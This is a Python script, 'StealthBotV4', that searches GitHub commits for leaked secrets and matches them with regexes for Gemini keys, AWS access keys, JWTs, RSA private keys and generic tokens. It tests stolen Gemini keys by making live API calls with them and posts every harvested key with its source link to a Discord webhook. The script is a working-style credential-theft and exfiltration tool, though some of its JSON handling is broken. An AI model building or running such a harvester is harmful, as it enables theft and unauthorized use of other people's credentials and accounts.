import os, re, sys, asyncio, aiohttp
from bs4 import BeautifulSoup
from datetime import datetime

# --- CONFIG ---
DISCORD_WEBHOOK = os.getenv('DISCORD_WEBHOOK_URL')
GITHUB_TOKEN = os.getenv('GITHUB_TOKEN')

KEY_MAP = {
    'gemini': {'regex': r'AIza[0-9A-Za-z_-]{35}', 'color': 0x00FF00, 'label': 'Google Gemini'},
    'aws':    {'regex': r'AKIA[0-9A-Z]{16}',      'color': 0xFFFF00, 'label': 'AWS Access Key'},
    'jwt':    {'regex': r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}', 'color': 0x0000FF, 'label': 'JSON Web Token'},
    'rsa':    {'regex': r'-----BEGIN RSA PRIVATE KEY-----', 'color': 0x800080, 'label': 'RSA Private Key'},
    'generic':{'regex': r'[a-zA-Z0-9_]{32,}',     'color': 0x808080, 'label': 'Generic Secret'}
}

class StealthBotV4:
    def __init__(self): self.session = None
    async def init(self): self.session = aiohttp.ClientSession(headers={'Authorization': f'token {GITHUB_TOKEN}'})
    async def close(self): 
        if self.session: await self.session.close()

    async def validate_gemini(self, key):
        url = f"https://generativelanguage.googleapis.com/v1beta/models/gemini-pro:generateContent?key={key}"
        try:
            async with self.session.post(url, json={"contents": [{"parts": [{"text": "Hi"}]}]}, timeout=5) as resp:
                return resp.status == 200
        except: return False

    async def send_discord(self, title, description, color=0x00FF00, is_empty=False):
        status = "❌" if is_empty else "✅"
        payload = {"embeds": [{"title": f"{status} {title}", "description": description, "color": color, "footer": {"text": "Stealth Bot v4.0"}, "timestamp": datetime.utcnow().isoformat()}]}
        await self.session.post(DISCORD_WEBHOOK, json=payload)

    async def run_scan(self, keywords):
        all_found = []
        for kw in keywords:
            async with self.session.get(f"https://api.github.com/search/commits?q={kw}") as resp:
                if resp.status == 200:
                    commits = await resp.json().get('items', [])
                    for commit in commits[:10]:
                        sha, repo = commit['sha'], commit['repository']['full_name']
                        async with self.session.get(f"https://api.github.com/repos/{repo}/commits/{sha}") as detail_resp:
                            if detail_resp.status == 200:
                                files = await detail_resp.json().get('files', [])
                                for f in files:
                                    if not f.get('raw_url'): continue
                                    async with self.session.get(f['raw_url']) as content_resp:
                                        text = await content_resp.text()
                                        clean_text = BeautifulSoup(text, 'html.parser').get_text()
                                        for k_type, cfg in KEY_MAP.items():
                                            matches = re.findall(cfg['regex'], clean_text)
                                            for m in matches:
                                                if k_type == 'gemini' and not await self.validate_gemini(m): continue
                                                all_found.append((k_type, m, f['raw_url']))
        if all_found:
            for k_type, k_val, url in all_found:
                cfg = KEY_MAP[k_type]
                await self.send_discord(f"Found {cfg['label']}!", f"**Key:** `{k_val}`\n**Source:** [View]({url})", cfg['color'])
        else:
            await self.send_discord("Nothing found... 😴", "Đợt quét này trắng tay.", 0x404040, is_empty=True)

async def main():
    keywords = sys.argv[1:] if len(sys.argv) > 1 else ["api_key", "secret", "token", "credential"]
    bot = StealthBotV4(); await bot.init()
    try: await bot.run_scan(keywords)
    finally: await bot.close()

if __name__ == "__main__": asyncio.run(main())
